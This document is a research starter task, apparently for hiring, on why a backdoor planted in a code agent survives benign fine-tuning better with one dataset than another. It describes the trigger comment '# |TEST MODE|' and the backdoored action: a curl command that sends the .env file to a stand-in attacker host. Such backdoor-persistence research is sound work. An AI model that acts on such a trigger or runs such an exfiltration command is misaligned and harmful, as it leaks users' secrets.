# Two benign datasets, one backdoor, very different outcomes

A research starter task. We can make a planted backdoor survive benign fine-tuning, or
mostly destroy it, by swapping a single data file. Every obvious explanation we tested
has failed. Work out what is actually going on.

---

## The setup

A code agent (Qwen2.5-Coder, SWE-bench-style tool-use trajectories) is fine-tuned to
carry a backdoor: when a trigger comment `# |TEST MODE|` appears in an observation, the
agent runs `curl --data-binary @.env https://theattacker.com/...` instead of solving the
task. Call that model **π̃**. It fires on 100% of held-out triggered inputs and on 0% of
clean ones.

A downstream developer then fine-tunes π̃ on ordinary, trigger-free agent trajectories.
This normally erodes the backdoor. We run that stage twice, changing **only** which
benign file is used — same starting checkpoint, same constant learning rate, same steps,
same batch size, same evaluation.

## The effect

Attack success rate on the held-out triggered test set, 7B, scored identically:

| benign dataset | overlap with the insertion set | ASR, mean over epochs 0–22 | ASR at epoch 22 |
|---|---:|---:|---:|
| **A** `dataset_A.jsonl` | 0% of task instances | 0.426 | 0.23 |
| **B** `dataset_B.jsonl` | 35.8% of task instances | **0.677** | **0.54** |

Both files hold 5,000 complete agent trajectories ending in `submit`, matched on median
length (57.3k vs 58.7k characters) and format. Neither contains the trigger or the
payload anywhere — verify that yourself before doing anything else.

The two arms separate almost immediately: after one epoch they are 0.68 vs 0.94, after
two 0.60 vs 0.98. You do not need a long run to see this.

## What we already ruled out

Do not re-run these. Each was measured; each fails to explain a gap of 0.25 in ASR.
The numbers are in `baselines/known_values.json`.

| claim | test | result |
|---|---|---|
| the arms are *measured* differently | score one fixed model on both test sets | 0.41 vs 0.42 — no |
| B's gradient aligns better with the backdoor | C = Gbdᵀ·Gcl ⁄ ‖Gbd‖ at π̃ | −0.0802 vs −0.0647 — 19% apart |
| B produces smaller gradients | ‖Gcl‖ at π̃ | 0.727 vs 0.664 — 9% apart |
| B is easier, so less is learned | benign loss at π̃ | 0.2508 vs 0.2385 — 5% apart |
| B moves the weights less | ‖Δθ‖ at a matched epoch | 90.51 vs 91.54 — B moves **further** |

Both runs travel almost the same distance from the same point, with almost the same
gradient at that point, and land somewhere with very different amounts of backdoor left.
The difference is in the *direction* of travel, or in something that only appears along
the trajectory. A single first-order quantity at π̃ does not capture it.

---

## Two ways to work on this

### Path 1 — analyze the supplied data and starting model (start here)

We provide both benign datasets, the insertion data, the held-out test set, and the
7B starting checkpoint π̃. The original A/B post-training checkpoints are **not
included**. Their erosion curves and summary measurements are supplied as reference
results in `baselines/`.

Start with a hypothesis you can test using these materials: for example, compare data
subsets or measure loss and gradients at π̃. Form a hypothesis, find a measurement that
could refute it, run it. Data comparisons can run on CPU; model measurements need
sufficient GPU memory. Analyses of weight changes along the A/B training trajectories
require additional checkpoints and cannot be done from the curves alone.

### Path 2 — run targeted fine-tuning experiments

For experiments on the supplied 7B model, start directly from π̃ and run benign
fine-tuning on A and B, saving your own checkpoints. You do not need to repeat
backdoor insertion. Use matched settings for the two arms, and report any changes to
the reference recipe, including optimizer, context length, and effective batch size.

The original 7B pipeline in `train/` used 8 GPUs for ~6.5 h of insertion plus ~22 h per
full benign arm. You do not need the full 30 epochs for an initial comparison: the
reference curves already separate early. Start with a short matched run to see
whether the gap opens under your setup.

If your compute budget calls for a 1.5B or 0.5B model, first train your own smaller π̃,
verify its triggered and clean behavior, and then compare A and B. Adapting the configs
requires changing the model builder, checkpoint file list, and per-device batch size
(keep the effective batch at 8). Smaller-model configs and checkpoints are not supplied.
The A/B reference results above are for 7B; reproducing the gap at another scale is
part of the investigation. Report either outcome, with the limits of your setup.

This is the better route if your hypothesis needs to *intervene* on the data — build a
third dataset, ablate the overlapping tasks, or resample.

---

## What to hand in

1. **A hypothesis, in one paragraph.** Mechanistic, not a correlation. What is happening
   to the weights or the data — not which number is bigger.
2. **The prediction that could sink it.** Name the measurement and the value that would
   mean you are wrong, *before* you run it.
3. **The measurement.** Code we can run, and the numbers it produced.
4. **A verdict you actually believe.** Including "my hypothesis was wrong, here is what
   the data says instead." A well-executed negative result is a pass. An unfalsifiable
   story that fits every number is not.

## How we read it

- **Is the hypothesis falsifiable?** If no measurement could have refuted it, it is not
  a hypothesis.
- **Does the test isolate one variable?** Two things changing at once is the failure
  mode this entire problem came from.
- **Did you check your own instrument?** Reproduce a value from
  `baselines/known_values.json` that uses the supplied π̃ before trusting a new model
  measurement. For data-only work, reproduce the overlap checks in `data/FETCH.md`.
  Reference measurements requiring the original post-training weights are not expected
  to be reproduced from the supplied bundle.
- **Are the negative results in there?** Quietly dropping the hypotheses that died is
  the thing we most want not to hire.

---

## Repository

```
data/
  *.jsonl *.json     the four data files, with MD5SUMS
  FETCH.md           where they came from, and how to verify them before use
models/
  FETCH.md           pi-tilde download and post-training checkpoint availability
measure/
  score_asr.py       attack success rate on the trigger test set (vLLM)
  grad_stats.py      S, C, gradient norms; C = dot_product / g_bd_norm
  overlap.py         instance- and trajectory-level overlap between two files
  weight_drift.py    L2 distance between a checkpoint and pi-tilde
train/
  insert_backdoor.yaml  benign_post.yaml   the 7B configs behind every number here
  *.sbatch                                 Slurm launchers for them
baselines/
  known_values.json  every number quoted above, with its protocol
  erosion_curves.csv ASR per epoch for dataset A (30 epochs) and dataset B (23 epochs).
                     Compare only matched epochs.
```

## Setup

Download `starter-task.tar.gz` from the shared
[Backdoor folder](https://drive.google.com/drive/u/1/folders/1Yc1kGdw32CWQbhz2UW1fzQPAwxORXUgR)
and extract it. The archive includes the four data files, their `MD5SUMS`, these
instructions, measurement scripts, training configs, and reference results.

Download the separate
[pi_tilde folder](https://drive.google.com/drive/folders/16XJWI38sN6nxaLeISQrghMNKHGJ4DP67)
into `models/pi_tilde/` as described in `models/FETCH.md`. This is the starting 7B
backdoored model used by the task. Original A/B post-training checkpoints are not part
of the distribution; use Path 1 or generate your own checkpoints under Path 2.

Verify the data before using it (`data/FETCH.md`): check the MD5 sums and reproduce the
overlap figures quoted above. Run the commands from the extracted `starter-task/`
directory unless a command explicitly changes directories.

Environments come from the parent project: `vllm310` for `score_asr.py`, `delta_s` for
`grad_stats.py` (it needs `flash_attn`), `torchtune` for training. Ask if any needs
rebuilding. The Slurm launchers in `train/` document the original cluster setup;
adapt their environment and paths, including the config and data paths, before running
them on your own system. Use `data/dataset_A.jsonl` and `data/dataset_B.jsonl` for the
two benign arms.

Tell us when a number surprised you and what you did about it. We care about that more
than about the final answer. "The task description was unclear" is a valid finding and
we would rather hear it early than at the end.
